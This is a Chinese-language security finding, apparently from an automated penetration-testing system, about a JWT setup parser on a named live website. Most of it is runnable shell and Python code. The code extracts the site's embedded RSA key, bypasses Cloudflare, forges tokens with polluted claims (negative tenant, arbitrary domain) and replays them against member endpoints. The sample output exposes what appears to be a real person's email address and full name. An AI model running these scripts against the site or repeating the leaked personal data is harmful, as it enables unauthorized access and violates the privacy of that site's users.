# /v1/api/auth/setup 明文解析器契约歧义（重复键逗号拼接 / tenant 负数 / domain 不校验 / 未知键静默丢弃）

来源：task#5 / finding_id=21（verdict=verified、status=confirmed），2026-11-02 ARTEX 执行节点实测。
同接口的另一条 high 条目：**id=506**（跨租户读会员 PII）。本条只讲解析器契约，别当提权用。

## 0. 摘要

setup 拿客户端用公开 RSA-2048 公钥加密的明文，解密后签 HS256 游客 JWT。服务端自己解析这段明文：

| 键 | 行为（实测） |
|---|---|
| `nonce` | 原样写进 claim `no`；**重复键不走 last-wins，而是逗号拼接**：`nonce=a1&nonce=b2` → `"no":"a1,b2"` |
| `tenant` | 原样写进 `ti`，**不做数值约束**：`tenant=-1` → `"ti":"-1"`，签名照样成功 |
| `lang` / `domain` / `market` | 解析进来但只在部分 claim 体现；**domain 完全不校验** |
| `ua` / `exp` / `do` | 客户端写了也**静默丢弃、覆盖不了**服务端自带值 |
| 其他未知键 | 静默忽略 |

结论定位：
- 身份字段（no / ti）可被客户端任意填且可被污染 → 适合做解析器差分、ti 负数探测、审计下游对 no 的拆分逻辑；
- **claim 歧义本身不提权**：14 枚变体 token 打 `/v1/asset/wallet/overview` 等数据面全部 403，KYC 恒 200，与游客基线完全一致。

## 1. 前置条件

1. 从前端主包 chunk 里取硬编码 `rsaPublicKey`（base64 主体），PEM 化：
```bash
BASE=https://www.vw996.com
curl -sS --http1.1 --compressed "$BASE/zh-cn" -H 'ngsw-bypass: true' -o idx.html
CH=$(grep -o '/chunk-[A-Z0-9]*\.js' idx.html | head -1); [ -z "$CH" ] && CH=/chunk-XAU7WKJ6.js
curl -sS "$BASE$CH" -o chunk.js
B64=$(grep -o 'rsaPublicKey[^,}"]*' chunk.js | head -1 | cut -d'"' -f2 | sed 's/^rsaPublicKey://;s/^"//')
{ echo '-----BEGIN PUBLIC KEY-----'; echo "$B64" | fold -w64; echo '-----END PUBLIC KEY-----'; } > pub.pem
```
2. 过 Cloudflare：走 mitm 代理、`curl --http1.1`、头 `ngsw-bypass: true`，Origin/Referer 指向站点。
3. 命中 CF 4545B 挑战页 → 原 payload 重试；不需要账号、不需要指纹头。

## 2. 复现

### 2.1 通用铸造函数
```bash
mint() {  # $1=明文串  $2=输出json
  printf '%s' "$1" > pt.tmp
  S=$(openssl pkeyutl -encrypt -pubin -inkey pub.pem -pkeyopt rsa_padding_mode:pkcs1 -in pt.tmp | base64 -w0)
  S=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$S")
  curl -sS --http1.1 --compressed "$BASE/v1/api/auth/setup?s=$S" \
    -H 'ngsw-bypass: true' -H "Origin: $BASE" -H "Referer: $BASE/zh-cn" \
    -H 'Accept: application/json' -o "$2" -w 'setup %{http_code} %{size_download}\n'
  python3 - "$2" <<'EOF'
import json,base64,sys
t=json.load(open(sys.argv[1]))['data']; open('tok.txt','w').write(t)
p=t.split('.')[1]; print('payload:',base64.urlsafe_b64decode(p+'='*(-len(p)%4)).decode())
EOF
}
```

### 2.2 重复键 → no 被逗号污染
```bash
mint 'nonce=a1&nonce=b2&lang=zh-cn&domain=www.vw996.com&tenant=1&market=1' dupno.json
# 期望：setup 200
# payload: {"no":"a1,b2","la":"zh-cn","ti":"1","ua":"...","do":"www.vw996.com","exp":...}
```

### 2.3 tenant 负数 + domain 不校验，再跨域复用
```bash
mint 'nonce=n1&lang=zh-cn&domain=evil.example.com&tenant=-1&market=1' neg.json
# 期望：setup 200，payload {"no":"n1","ti":"-1","do":"evil.example.com",...}

curl -sS --http1.1 --compressed "$BASE/v1/member/kyc/getmemberbasicinfo" \
  -H "Authorization: Bearer $(cat tok.txt)" -H "Origin: $BASE" -H "Referer: $BASE/zh-cn" \
  -w '\n%{http_code} %{size_download}\n'
# 期望：200 237B
# {"success":true,"code":"200","message":null,"data":{"uid":"7932497","email":"2544284998@qq.com","fullName":"于学堂",...}}
```

### 2.4 负面对照：歧义不提权
```bash
curl -sS --http1.1 --compressed "$BASE/v1/asset/wallet/overview" \
  -H "Authorization: Bearer $(cat tok.txt)" -H "Origin: $BASE" -H "Referer: $BASE/zh-cn" \
  -w '\n%{http_code} %{size_download}\n'
# 期望：403 73B {"code":"403","message":"Status403Forbidden"}
```

## 3. 判据

- dup：payload 的 `no` == `a1,b2` → 重复键是拼接不是覆盖；
- neg：payload 的 `ti` == `-1` 且 setup 200 → tenant 无数值校验；
- cross-domain：token 的 `do` 是别人的域，打 www 仍 200 拿到 uid/email/fullName → domain 不校验；
- 不提权：wallet/overview 403，KYC 200（与普通游客 token 一致）。

## 4. 常见失败原因

- 密文没 URL 编码直接拼 `?s=` → 参数被截断，400/422；
- 少了 `ngsw-bypass: true` 或走 HTTP/2 → Cloudflare / Angular SW 挡回 4xx；
- 明文里加了 `ua`/`exp`/`do` 以为能覆盖 → payload 里仍是服务端原值，别误判「注入成功」；
- 重复键只加不删：若只想验证拼接，第二个 nonce 必须与第一个不同，否则无法区分 last-wins；
- chunk 哈希随版本轮换，硬编码 `/chunk-XAU7WKJ6.js` 会 404，需先抓首页。

## 5. 边界

- 只影响「游客身份字段的形状」，不越权：没有任何变体换来会员级视图；
- 每个 claim 歧义都必须用数据面接口回打做差分，单看 payload 只证明解析行为、不证明业务影响；
- 与 id=506 的分工：506 证明 tenant 维度数据面断层（提权面），本条证明解析器契约被泛化（可污染面）。两者共用同一前置与铸造代码。

## 6. 原始产物

/opt/artex/data/tasks/5/i352/（mint.sh / one.sh / probe.sh / tok_dom_evil.jwt / tok_noncemno.jwt / 各 step 的 payload 与响应）